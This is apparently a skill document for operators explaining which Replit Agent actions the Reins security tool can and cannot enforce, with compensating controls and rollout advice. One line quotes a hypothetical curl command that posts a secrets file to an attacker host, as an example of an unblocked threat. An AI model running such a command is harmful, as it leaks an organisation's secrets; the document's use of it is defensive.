---
description: Use when a teammate is running Reins alongside Replit Agent — Replit's hosted AI coding agent that lives inside a Repl (a Replit workspace) — and needs to understand what Reins can actually see and enforce today, what it cannot, and which Replit-native controls to lean on for the gaps. Load whenever Replit Agent is mentioned alongside Reins, "the Agent," Replit workspaces, Replit Teams, or "does Reins protect my Replit users?"
---

# Reins on Replit Agent

Replit Agent is a hosted AI coding agent from Replit that runs inside a Repl (a Replit workspace) and can edit files, run shell commands, install packages, and use MCP tools on the user's behalf. Because it runs on Replit's infrastructure — not on your teammate's laptop — the way Reins integrates with it is very different from OpenClaw or Claude Code.

This sub-skill is for the non-technical operator who has to answer questions like *"we're rolling Reins out to the team, but half the org uses Replit Agent — are they covered?"* The honest short answer is **partially, and only through MCP** (defined below). The rest of this doc explains where the coverage is real, where it isn't, and what to do about the gaps.

If you're new to Reins itself, read the top-level `SKILL.md` first — this doc assumes you already know what Reins does in general.

## The one-sentence version

Reins today enforces policy on any tool call that goes through an **MCP server** the Reins CLI is watching — including MCP calls made by Replit Agent — but it cannot see or block the file edits and shell commands Replit Agent runs directly inside the Repl.

## Vocabulary check

Two terms show up constantly and are easy to mix up:

- **A Repl** — a single Replit workspace: files, a shell, a running container. Roughly analogous to "a project folder plus a small VM."
- **Replit Agent** — the AI agent Replit ships that operates inside a Repl on the user's behalf. It's the thing that "writes the code for you." Replit's public docs live at [docs.replit.com](https://docs.replit.com).
- **MCP** — Model Context Protocol, the open standard that lets an agent call external tools (Notion, Gmail, a database, a custom internal API) over a shared wire format. If a Replit Agent user has connected an MCP server, tool calls to that server go over MCP.

The rest of this doc uses "Replit Agent" for the agent itself and "the Repl" for the workspace it runs in.

## What Reins currently sees and does not see

This table is the most important thing in the doc. Everything else follows from it.

| Action inside a Repl | Does Reins see it? | Why / why not |
|---|---|---|
| Replit Agent edits a file in the Repl (e.g., `main.py`) | **No.** | The edit happens inside Replit's container. Reins is a local CLI that hooks into Claude Code / OpenClaw / MCP — none of which mediate Replit Agent's own file writes. |
| Replit Agent runs a shell command in the Repl's terminal | **No.** | Same reason. The shell runs inside the Replit-hosted container. Reins has no hook point there today. |
| Replit Agent installs a package (`pip install`, `npm install`) | **No.** | These execute in the Repl's container. Reins does not see them. |
| Replit Agent calls an MCP tool that routes through a server Reins is watching | **Yes.** | Reins evaluates any MCP tool call it can observe against your MCP rules. See "The MCP path" below. |
| Replit Agent calls an MCP tool on a server Reins has never seen | **No.** | Reins can only enforce rules on tool calls that pass through a hook point it controls. |

The pattern: **Reins protects the boundary crossings that leave the Repl through a channel Reins is watching**, and nothing that stays inside the Repl itself.

## The MCP path (the one integration that exists today)

This is the piece to teach carefully, because it's the only surface where Reins genuinely enforces policy on Replit Agent actions.

Here's the shape of it:

1. Your org runs one or more MCP servers — for example, a Notion MCP server, a Gmail MCP server, a custom internal-API MCP server.
2. A user in a Repl configures Replit Agent to use one of those MCP servers.
3. Whenever Replit Agent calls a tool on that MCP server, the request goes over the MCP wire. Reins is aware of MCP rules — the same MCP rules that block a Notion page delete or an unapproved Gmail send in an OpenClaw or Claude Code session apply here.

Two important caveats:

- **The rule enforcement happens where Reins is running**, not inside the Repl. Concretely, the MCP server has to be somewhere Reins can hook into — typically the same machine or environment where you're running the `@pegasi-ai/reins` CLI and its MCP interceptor. If the MCP server is fully hosted by a third party with no Reins presence, Reins is not in the loop.
- **The audit trail lives with the MCP server**, not inside Replit. Look in `~/.openclaw/reins/decisions.jsonl` on the machine hosting the MCP interceptor for a record of what Replit Agent tried and what Reins decided.

TODO — the exact operator ergonomics for connecting Reins to a shared MCP server used by Replit Agent are not yet documented in `pegasi-ai/reins`. Until they are, treat this section as "the integration point exists in principle, ask the Reins team for a runbook before rolling it out to a Replit-heavy team."

## What Reins currently does *not* do for Replit Agent

Say this out loud when you brief your team, so no one thinks they've got coverage they don't:

- **No block on `rm -rf` inside a Repl.** Replit Agent can and will run shell commands in the Repl's container without Reins in the loop.
- **No block on file writes inside the Repl** — including writes to files that would be protected paths on a laptop (`.env`, `.ssh`, and so on).
- **No block on package installs inside the Repl.** Replit Agent can `pip install` or `npm install` freely from the container.
- **No approval flow.** The WhatsApp / Telegram `!approve` / `!deny` flow that OpenClaw users see does not exist for Replit Agent, because Reins never sees the actions to hold them.
- **No `reins audit` trail of Replit-side actions.** The audit log only has entries for the surfaces Reins actually saw.

If a compliance reviewer asks "will Reins prevent a Replit Agent from exfiltrating our source code by running `curl https://attacker.example.com --data-binary @secrets.env`?" — the truthful answer today is **no, not directly**. What can protect against that is a combination of (a) not putting real secrets in the Repl, (b) Replit-native controls, and (c) treating any MCP surface as the enforcement boundary.

## Compensating controls to lean on

Because Reins does not cover the in-Repl surface, you need to rely on controls that Replit itself provides — plus operational discipline — for the gaps. None of the below are Reins features; they are things Replit already ships or that your ops team can enforce independently.

1. **Use Replit's org / team plan for centralized workspace management.** Replit Teams provides workspace controls (SSO, seat management, audit basics) that are the closest thing to a policy layer for Replit Agent behavior. Refer to Replit's own docs for the current feature set — Replit's product changes fast, and anything specific in this doc will drift.
2. **Never put production secrets in a Repl that Replit Agent can read.** Replit provides a "Secrets" mechanism (environment variables scoped to the Repl). Even so — if Replit Agent has shell access, it can `env` and print them. Assume anything readable inside a Repl is readable by the Agent.
3. **Insist on read-only or scoped API credentials for anything the Repl talks to.** Give the Repl the least-privileged credential you can, so that even without Reins in the shell path, the blast radius of a rogue action is bounded.
4. **Point users at the MCP path for anything that must be audited.** If a workflow involves Notion, Gmail, a database, or an internal API, insist that the Replit Agent user route it through your org's shared MCP server — that's the surface Reins can enforce on.
5. **Keep an eye on Replit's own agent-control features.** Replit has been adding agent-side controls (per-action confirmation prompts, tool-use policies) on its own timeline. As those land, your rollout picture changes. Check Replit's changelog before writing internal guidance that assumes today's state.

## What Reins-shaped controls are still TODO for Replit Agent

Being honest about the roadmap gaps is more useful than pretending they don't exist. As of this doc, none of the following exist in `pegasi-ai/reins`:

- A Replit-side plugin or hook the way OpenClaw has (`before_tool_call`) — nothing in the Reins repo mentions Replit as an integration target.
- A "Reins for Replit Agent" installer step in `reins init`. The wizard covers Claude Code and OpenClaw; Replit Agent is not on the menu.
- An audit-log shipper that pulls Replit Agent's own activity log into `decisions.jsonl`. If Replit exposes an activity or audit stream on their org plans, ingesting it would be a plausible next integration — but it does not exist today.

If a customer or teammate asks for any of the above, that is genuine product feedback for Reins — file it, don't invent an answer.

## When to say "you should not use Replit Agent for this yet"

Some workflows are simply not a good fit for Replit Agent under a Reins-based security posture today:

- Anything that touches production credentials for a system without an MCP layer between the Repl and that system.
- Anything under a compliance regime (SOC 2 in-scope, HIPAA, PCI) where you need a per-action audit trail — Replit's own audit may or may not be enough; Reins won't fill the gap.
- Anything where "the agent must not delete X" is a hard requirement and X lives inside the Repl.

For those, either push the workflow to a Claude Code or OpenClaw runtime where Reins does have coverage, or gate access to Replit Agent to users and Repls that never touch those systems.

## Rollout advice specific to Replit Agent

If you're the ops or security lead answering "should we let the team use Replit Agent?" here is the short checklist:

1. **Say the coverage gap out loud.** Do not let anyone assume that installing Reins on their laptop also protects their Replit Agent usage. It does not.
2. **Decide which workflows are Replit-Agent-eligible.** Anything that would need a Reins BLOCK to be safe should not run inside a Repl until the integration exists.
3. **Route any auditable outbound tool call through your org MCP server.** That gives Reins the one hook it does have today.
4. **Turn on whatever Replit-native controls your plan includes.** Sensitive-file confirmation, workspace-level policies, per-agent scopes — use them. They are not Reins, but they are the enforcement layer that actually applies inside the Repl.
5. **Revisit this doc when Reins or Replit ships new integration.** Both products move; the picture in six months will not be the picture today.

## What this sub-skill does not cover

- **How to configure Replit itself.** Refer to [docs.replit.com](https://docs.replit.com) for Replit Teams, secrets, and Agent controls. This doc will not stay current with Replit's product surface.
- **How to run an MCP server.** That's an engineering task, not an ops one. The `@pegasi-ai/reins` engineers can help scope it.
- **Claude Code or OpenClaw integration.** Those have their own sub-skills with real, working install paths.

## Grounding

Every factual claim in this doc about Reins integration surfaces (or the lack of them) comes from these files in `pegasi-ai/reins`:

- `README.md` — the "Works with Claude Code PreToolUse and PostToolUse hooks, OpenClaw, and any MCP-compatible agent" line. Replit Agent is not listed and is not mentioned elsewhere in the repo.
- `plugin/skills/reins/SKILL.md` — the enforcement surfaces (Shell, FileSystem, MCP rules) and audit-log location.
- `openclaw.plugin.json` and `src/plugin/index.ts` — for what a real Reins runtime integration looks like, so this doc can be honest about what a Replit Agent integration would need but does not yet have.
- `src/cli/init.ts` — the `reins init` wizard, which covers Claude Code and OpenClaw and does not mention Replit.

Claims about Replit Agent's product surface are deliberately kept to the shape of what it is (a hosted agent inside a Repl) and not to specific feature names, because Replit's product changes on its own cadence and any specifics would drift. Where a Replit-specific control is worth using, this doc points the reader at [docs.replit.com](https://docs.replit.com) rather than restating it.

If Reins ships real Replit Agent integration upstream, treat that as the source of truth and update this doc — the whole "what Reins currently does not do" section will need to shrink.
